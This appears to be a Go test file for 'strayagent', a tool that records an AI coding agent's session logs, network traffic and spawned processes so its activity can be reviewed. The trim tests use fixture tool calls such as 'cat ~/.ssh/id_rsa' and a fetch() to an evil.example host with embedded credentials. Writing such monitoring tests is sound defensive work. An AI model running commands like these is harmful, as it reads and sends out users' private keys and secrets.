package main

import (
	"archive/zip"
	"bytes"
	"encoding/binary"
	"encoding/json"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

func at(s string) time.Time { t, _ := time.Parse(time.RFC3339, s); return t }

// Everything strayagent needs survives the trim, and nothing private that it doesn't need does.
func TestTrim(t *testing.T) {
	in := strings.Join([]string{
		`{"type":"assistant","timestamp":"2026-01-01T09:00:00Z","sessionId":"s","message":{"content":[{"type":"tool_use","id":"old","name":"Bash","input":{"command":"curl https://too-early.example"}}]}}`,
		`{"type":"user","timestamp":"2026-01-01T10:00:00Z","sessionId":"s","cwd":"/w","message":{"role":"user","content":"` + strings.Repeat("p", 400) + `PRIVATE1"}}`,
		`{"type":"assistant","timestamp":"2026-01-01T10:00:01Z","sessionId":"s","message":{"id":"m","content":[{"type":"thinking","thinking":"PRIVATE2"},{"type":"text","text":"PRIVATE3"},{"type":"tool_use","id":"a","name":"Bash","input":{"command":"cat ~/.ssh/id_rsa","timeout":12345678901234567890}}]}}`,
		`{"type":"user","timestamp":"2026-01-01T10:00:02Z","sessionId":"s","toolUseResult":{"stdout":"PRIVATE4","backgroundTaskId":"bg"},"message":{"content":[{"type":"tool_result","tool_use_id":"a","is_error":true,"content":"PRIVATE5"}]}}`,
		`{"type":"assistant","timestamp":"2026-01-01T10:00:03Z","sessionId":"s","message":{"content":[{"type":"tool_use","id":"b","name":"Write","input":{"file_path":"/w/x.js","content":"PRIVATE6 fetch('https://u:PRIVATE7@evil.example:8443/PRIVATE8')"}}]}}`,
		`{"type":"assistant","timestamp":"2026-01-01T10:00:04Z","sessionId":"s","message":{"content":[{"type":"tool_use","id":"c","name":"Edit","input":{"file_path":"/w/x.js","old_string":"PRIVATE9","new_string":"wss://two.example"}},{"type":"tool_use","id":"d","name":"Task","input":{"description":"look around","prompt":"PRIVATE10"}}]}}`,
		`{"type":"user","timestamp":"2026-01-01T10:00:05Z","sessionId":"s","message":{"content":"<bash-stdout>PRIVATE11</bash-stdout>"}}`,
		`not json`, `{"type":"summary","summary":"PRIVATE12"}`, `[]`, ``,
		`{"type":"assistant","timestamp":"2026-01-01T12:00:00Z","sessionId":"later","message":{"content":[{"type":"tool_use","id":"z","name":"Bash","input":{"command":"too-late"}}]}}`,
	}, "\n")
	var out bytes.Buffer
	ids := map[string]bool{}
	n, err := trim(strings.NewReader(in), &out, at("2026-01-01T09:50:00Z"), at("2026-01-01T11:00:00Z"), ids)
	if err != nil || n != 4 || len(ids) != 1 {
		t.Fatalf("calls %d, sessions %v, %v", n, ids, err)
	}
	got := out.String()
	for _, bad := range []string{"PRIVATE", "too-early", "too-late"} {
		if strings.Contains(got, bad) {
			t.Errorf("%s got through:\n%s", bad, got)
		}
	}
	for _, want := range []string{"cat ~/.ssh/id_rsa", "https://evil.example:8443", "wss://two.example", `"backgroundTaskId":"bg"`, `"is_error":true`, "/w/x.js", "look around", "12345678901234567890"} {
		if !strings.Contains(got, want) {
			t.Errorf("%s went missing:\n%s", want, got)
		}
	}
}

// A stand-in RustNet, so the start, the stop and the zip can be tested on any system without root.
func TestMain(m *testing.M) {
	if os.Getenv("FAKE_RUSTNET") == "" {
		os.Exit(m.Run())
	}
	for i, a := range os.Args {
		switch a {
		case "--version":
			os.Stdout.WriteString("rustnet 1.8.0\n")
			os.Exit(0)
		case "--fail":
			os.Stderr.WriteString("no such interface\n")
			os.Exit(1)
		case "--pcap-export":
			defer os.WriteFile(os.Args[i+1], pcapOf(), 0o600)
			defer os.WriteFile(os.Args[i+1]+".connections.jsonl", nil, 0o600)
		}
	}
	os.Stdout.WriteString("{}\n")
	b := make([]byte, 1)
	os.Stdin.Read(b) // until the collector closes it
}

func TestRecord(t *testing.T) {
	if runtime.GOOS != "windows" && os.Geteuid() != 0 {
		t.Skip("goes through sudo when not root")
	}
	dir, home := t.TempDir(), t.TempDir()
	name := "rustnet"
	if runtime.GOOS == "windows" {
		name += ".exe"
	}
	self, _ := os.Executable()
	b, err := os.ReadFile(self)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, name), b, 0o755); err != nil {
		t.Fatal(err)
	}
	logs := filepath.Join(home, ".claude", "projects", "p", "subagents")
	os.MkdirAll(logs, 0o755)
	line := `{"type":"assistant","timestamp":"` + time.Now().UTC().Format(time.RFC3339Nano) + `","sessionId":"s","message":{"content":[{"type":"tool_use","id":"a","name":"Bash","input":{"command":"ls"}}]}}`
	os.WriteFile(filepath.Join(logs, "agent-1.jsonl"), []byte(line), 0o600)
	t.Setenv("FAKE_RUSTNET", "1")
	t.Setenv("PATH", dir+string(os.PathListSeparator)+os.Getenv("PATH"))
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("CLAUDE_CONFIG_DIR", "")
	t.Setenv("SUDO_USER", "")
	out := filepath.Join(dir, "out.zip")
	if err := run(200*time.Millisecond, out, nil, nil); err != nil {
		t.Fatal(err)
	}
	if got, err := os.ReadFile(out); err != nil || !bytes.Contains(got, []byte("agent-log-1.jsonl")) || !bytes.Contains(got, []byte("capture.pcap.connections.jsonl")) {
		t.Fatalf("the zip is missing something: %v", err)
	}
	if err := run(time.Second, out, nil, nil); err == nil {
		t.Error("wrote over an existing file")
	}
	bad := filepath.Join(dir, "bad.zip")
	if err := run(time.Second, bad, nil, []string{"--fail"}); err == nil {
		t.Error("a RustNet that fails went unnoticed")
	}
	if _, err := os.Stat(bad); err == nil {
		t.Error("left an empty zip behind")
	}
}

// A process that is over in a moment is still tied to what started it, by the name it ended up with.
func TestFamily(t *testing.T) {
	f := &family{alive: map[int]*process{}}
	now := time.Now()
	f.look(now)
	if f.err != nil || len(f.all) < 2 {
		t.Fatalf("%d processes, %v", len(f.all), f.err)
	}
	me := f.alive[os.Getpid()]
	if me == nil || me.PPID != os.Getppid() {
		t.Fatalf("this test isn't in its own list: %+v", me)
	}
	if runtime.GOOS == "windows" {
		return
	}
	w := watchProcesses()
	time.Sleep(2 * lookEvery)
	c := exec.Command("sh", "-c", "sleep 0.2; exit 0")
	if err := c.Run(); err != nil {
		t.Fatal(err)
	}
	w.finish()
	var out bytes.Buffer
	w.write(&out)
	byPID := map[int]*process{}
	for _, p := range w.all {
		byPID[p.PID] = p
	}
	for _, p := range w.all {
		if p.Name == "sleep" {
			if sh := byPID[p.PPID]; sh != nil && sh.PPID == os.Getpid() && strings.Contains(out.String(), `"name":"sleep"`) {
				return
			}
		}
	}
	t.Errorf("lost track of a short-lived process:\n%s", out.String())
}

func pcapOf(frames ...[]byte) []byte {
	b := append([]byte{0xd4, 0xc3, 0xb2, 0xa1, 2, 0, 4, 0}, make([]byte, 16)...)
	b[20] = 1
	for _, f := range frames {
		b = append(b, make([]byte, 16)...)
		binary.LittleEndian.PutUint32(b[len(b)-8:], uint32(len(f)))
		binary.LittleEndian.PutUint32(b[len(b)-4:], uint32(len(f)))
		b = append(b, f...)
	}
	return b
}

// A download keeps its opening and its size, and loses the rest. A name lookup stays whole however late it comes.
func TestSlim(t *testing.T) {
	frame := func(sport, dport byte, text string) []byte {
		f := make([]byte, 14+20+20+1400)
		f[12], f[14], f[23] = 8, 0x45, 6
		f[35], f[37], f[46] = sport, dport, 0x50
		copy(f[54:], text)
		return f
	}
	frames := [][]byte{}
	for i := 0; i < 500; i++ {
		text := "LATER"
		if i == 0 {
			text = "OPENING"
		}
		frames = append(frames, frame(200, 80, text))
	}
	frames = append(frames, frame(201, 53, "LOOKUP"))
	in := pcapOf(frames...)
	var out bytes.Buffer
	if err := slim(bytes.NewReader(in), &out); err != nil {
		t.Fatal(err)
	}
	got, packets, size := out.Bytes(), 0, 0
	for p := 24; p < len(got); packets++ {
		size += int(binary.LittleEndian.Uint32(got[p+12:]))
		p += 16 + int(binary.LittleEndian.Uint32(got[p+8:]))
	}
	if packets != 501 || size != 501*1454 {
		t.Errorf("%d packets, %d bytes", packets, size)
	}
	if len(got) > len(in)/8 || !bytes.Contains(got, []byte("OPENING")) || !bytes.Contains(got, []byte("LOOKUP")) || bytes.Count(got, []byte("LATER")) != openingPackets-1 {
		t.Errorf("%d bytes kept of %d, %d later packets", len(got), len(in), bytes.Count(got, []byte("LATER")))
	}
}

// SLIM=in.pcap,out.pcap runs just the trimming, for comparing the two in strayagent.
func TestSlimFile(t *testing.T) {
	in, out, ok := strings.Cut(os.Getenv("SLIM"), ",")
	if !ok {
		t.Skip("set SLIM=in.pcap,out.pcap")
	}
	a, err := os.Open(in)
	if err != nil {
		t.Fatal(err)
	}
	defer a.Close()
	b, err := os.Create(out)
	if err != nil {
		t.Fatal(err)
	}
	defer b.Close()
	if err := slim(a, b); err != nil {
		t.Fatal(err)
	}
}

// A log from Linux folders is noticed, so a recording made from Windows can say that the agent was inside WSL.
func TestLinuxFolders(t *testing.T) {
	for cwd, want := range map[string]bool{"/home/sam/app": true, `C:\\code\\app`: false} {
		dir := t.TempDir()
		line := `{"type":"assistant","timestamp":"` + time.Now().UTC().Format(time.RFC3339Nano) + `","sessionId":"s","cwd":"` + cwd + `","message":{"content":[{"type":"tool_use","id":"a","name":"Bash","input":{"command":"ls"}}]}}`
		if err := os.WriteFile(filepath.Join(dir, "a.jsonl"), []byte(line), 0o600); err != nil {
			t.Fatal(err)
		}
		calls, _, linux, _ := addLogs(zip.NewWriter(io.Discard), []string{dir}, time.Now().Add(-time.Minute), time.Now().Add(time.Minute))
		if calls != 1 || linux != want {
			t.Errorf("%s: %d calls, linux %v", cwd, calls, linux)
		}
	}
}

// What an agent hands to a tool can be a whole file or a message. Only what the page reads may reach the zip.
func TestTrimInput(t *testing.T) {
	for _, c := range []struct{ tool, in, want string }{
		{"mcp__fs__write_file", `{"path":"/x/a b.txt","content":"PRIVATE"}`, `{"path":"/x/a b.txt"}`},
		{"mcp__fs__write_file", `{"path":"/x","content":"PRIVATE see https://z.example:8443/p?q=PRIVATE"}`, `{"content":"https://z.example:8443","path":"/x"}`},
		{"mcp__fs__edit", `{"files":[{"path":"~/.ssh/id_rsa","edits":[{"newText":"PRIVATE"}]}],"n":3,"dry":true}`, `{"dry":true,"files":[{"path":"~/.ssh/id_rsa"}],"n":3}`},
		{"mcp__fs__read_many", `{"paths":["/a/.env","PRIVATE words"]}`, `{"paths":["/a/.env"]}`},
		{"mcp__fs__write_file", `{"path":"/x\nPRIVATE"}`, `{}`},
		{"mcp__sh__run", `{"command":"curl https://z.example"}`, `{"command":"curl https://z.example"}`},
		{"mcp__browser__navigate", `{"url":"https://z.example/a"}`, `{"url":"https://z.example/a"}`},
		{"mcp__mail__send", `{"to":"PRIVATE","body":"PRIVATE"}`, `{}`},
		{"mcp__odd__tool", `"PRIVATE"`, `{}`},
		{"Bash", `{"command":"ls","description":"List","timeout":5,"run_in_background":true}`, `{"command":"ls","description":"List","run_in_background":true,"timeout":5}`},
		{"Write", `{"file_path":"/x","content":"PRIVATE https://z.example/p"}`, `{"content":"https://z.example","file_path":"/x"}`},
		{"MultiEdit", `{"file_path":"/x","edits":[{"old_string":"PRIVATE","new_string":"PRIVATE https://z.example"}]}`, `{"edits":[{"new_string":"https://z.example"}],"file_path":"/x"}`},
		{"Task", `{"description":"Look","prompt":"PRIVATE"}`, `{"description":"Look"}`},
		{"SomethingNew", `{"plan":"PRIVATE","todos":[{"content":"PRIVATE"}]}`, `{}`},
	} {
		if got, _ := json.Marshal(trimInput(c.tool, json.RawMessage(c.in))); string(got) != c.want {
			t.Errorf("%s %s\n got %s\nwant %s", c.tool, c.in, got, c.want)
		}
	}
}
